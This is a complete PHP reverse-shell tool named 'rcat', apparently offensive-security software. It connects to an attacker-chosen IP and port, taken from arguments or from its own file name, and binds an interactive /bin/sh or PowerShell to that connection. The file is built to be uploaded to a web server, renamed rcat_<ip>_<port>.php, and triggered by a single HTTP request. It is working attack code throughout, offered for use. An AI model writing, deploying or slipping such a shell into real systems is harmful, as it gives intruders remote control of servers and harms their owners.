<?php

declare(strict_types=1);

// Single-file reverse connector. Rename to rcat_<ip>_<port>.php.

set_time_limit(0);
ignore_user_abort(true);

const RCAT_NAME = 'rcat';
const RCAT_VERSION = '0.1';

const RCAT_HELP = RCAT_NAME . ' ' . RCAT_VERSION . "\n"
    . "xct (@xct_de)\n"
    . "simple nc clone\n"
    . "\n"
    . "USAGE:\n"
    . "    rcat connect <ip> <port>\n"
    . "\n"
    . "Or rename this file to rcat_<ip>_<port>.php and request it.\n";

function rcat_is_cli(): bool
{
    return PHP_SAPI === 'cli';
}

function rcat_out(string $text): void
{
    if (rcat_is_cli() && defined('STDOUT')) {
        fwrite(STDOUT, $text);
        fflush(STDOUT);
        return;
    }
    echo $text;
    if (function_exists('flush')) {
        flush();
    }
}

function rcat_err(string $text): void
{
    if (defined('STDERR')) {
        fwrite(STDERR, $text);
        fflush(STDERR);
        return;
    }
    error_log($text);
}

function rcat_fail(string $message, int $code = 101): never
{
    rcat_err("rcat: {$message}\n");
    if (!rcat_is_cli() && function_exists('http_response_code')) {
        http_response_code(500);
    }
    exit($code);
}

function rcat_configure($stream): void
{
    if (!is_resource($stream)) {
        return;
    }
    if (function_exists('stream_set_read_buffer')) {
        @stream_set_read_buffer($stream, 0);
    }
    if (function_exists('stream_set_write_buffer')) {
        @stream_set_write_buffer($stream, 0);
    }
    @stream_set_chunk_size($stream, 1024);
}

/**
 * @param array<int, array{0:resource, 1:resource}> $pairs
 */
function rcat_relay(array $pairs): void
{
    $active = [];
    foreach ($pairs as $index => $pair) {
        $read = $pair[0];
        $write = $pair[1];
        if (!is_resource($read) || !is_resource($write)) {
            continue;
        }
        rcat_configure($read);
        rcat_configure($write);
        @stream_set_blocking($read, false);
        $active[$index] = ['read' => $read, 'write' => $write, 'open' => true];
    }

    while (true) {
        $readStreams = [];
        $map = [];
        foreach ($active as $index => $state) {
            if (!$state['open']) {
                continue;
            }
            $read = $state['read'];
            if (!is_resource($read)) {
                $active[$index]['open'] = false;
                continue;
            }
            $readStreams[] = $read;
            $map[(int) get_resource_id($read)] = $index;
        }

        if ($readStreams === []) {
            return;
        }

        $write = null;
        $except = null;
        $selected = @stream_select($readStreams, $write, $except, null);
        if ($selected === false) {
            exit(0);
        }

        foreach ($readStreams as $read) {
            $index = $map[(int) get_resource_id($read)] ?? null;
            if ($index === null || !isset($active[$index]) || !$active[$index]['open']) {
                continue;
            }

            $chunk = @fread($read, 1024);
            if ($chunk === false) {
                exit(0);
            }
            if ($chunk === '') {
                if (@feof($read)) {
                    $active[$index]['open'] = false;
                    continue;
                }
                usleep(1000);
                continue;
            }

            $dest = $active[$index]['write'];
            if (!is_resource($dest)) {
                exit(0);
            }

            rcat_write_all($dest, $chunk);
        }
    }
}

function rcat_write_all($stream, string $data): void
{
    $offset = 0;
    $length = strlen($data);
    while ($offset < $length) {
        $written = @fwrite($stream, substr($data, $offset));
        if ($written === false || $written === 0) {
            exit(0);
        }
        $offset += $written;
    }
    if (@fflush($stream) === false) {
        rcat_fail(
            "failed to flush stream",
            101
        );
    }
}

function rcat_connect_socket(string $ip, string $port)
{
    $socket = @stream_socket_client('tcp://' . $ip . ':' . $port, $errno, $errstr);
    if ($socket === false) {
        rcat_fail(
            "failed to connect to tcp://{$ip}:{$port}: {$errno} {$errstr}",
            101
        );
    }
    rcat_configure($socket);
    return $socket;
}

function rcat_connect_linux(string $ip, string $port): void
{
    $socket = rcat_connect_socket($ip, $port);

    $process = @proc_open(
        ['/bin/sh', '-i'],
        [0 => $socket, 1 => $socket, 2 => $socket],
        $pipes
    );
    if (!is_resource($process)) {
        @fclose($socket);
        rcat_fail(
            "failed to start shell",
            101
        );
    }

    @proc_close($process);
}

function rcat_connect_windows(string $ip, string $port): void
{
    $socket = rcat_connect_socket($ip, $port);

    // shortcut: stderr is a separate pipe; PHP proc_open cannot request handle merge.
    $process = @proc_open(
        ['powershell'],
        [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']],
        $pipes,
        null,
        null,
        ['bypass_shell' => true]
    );
    if (!is_resource($process) || !isset($pipes[0], $pipes[1], $pipes[2])) {
        @fclose($socket);
        foreach ([0, 1, 2] as $i) {
            if (isset($pipes[$i]) && is_resource($pipes[$i])) {
                @fclose($pipes[$i]);
            }
        }
        rcat_fail(
            "failed to start shell",
            101
        );
    }

    rcat_relay([
        [$pipes[1], $socket],
        [$pipes[2], $socket],
        [$socket, $pipes[0]],
    ]);

    @fclose($pipes[0]);
    @fclose($pipes[1]);
    @fclose($pipes[2]);
    @fclose($socket);
    @proc_close($process);
}

function rcat_target_from_filename(): ?array
{
    $name = basename(__FILE__);
    if (str_ends_with(strtolower($name), '.php')) {
        $name = substr($name, 0, -4);
    }
    $parts = explode('_', $name);
    if (count($parts) !== 3) {
        return null;
    }

    $port = strtok($parts[2], '.');
    if ($port === false) {
        $port = '';
    }
    return [$parts[1], $port];
}

$args = rcat_is_cli() && isset($argv) && is_array($argv) ? array_slice($argv, 1) : [];

if ($args !== []) {
    $first = $args[0];
    if ($first === '-h' || $first === '--help') {
        rcat_out(RCAT_HELP);
        exit(0);
    }
    if ($first === '-V' || $first === '--version') {
        rcat_out(RCAT_NAME . ' ' . RCAT_VERSION . "\n");
        exit(0);
    }
    if ($first === 'connect' && isset($args[1], $args[2])) {
        rcat_out('Connecting to ' . $args[1] . ':' . $args[2] . "\n");
        $ip = $args[1];
        $port = $args[2];
    } else {
        rcat_err("error: expected 'connect <ip> <port>' or a rcat_<ip>_<port>.php filename\n");
        exit(2);
    }
} else {
    $target = rcat_target_from_filename();
    if ($target === null) {
        rcat_out(RCAT_HELP);
        exit(0);
    }
    [$ip, $port] = $target;
}

if (PHP_OS_FAMILY === 'Windows') {
    rcat_connect_windows($ip, $port);
} else {
    rcat_connect_linux($ip, $port);
}

exit(0);
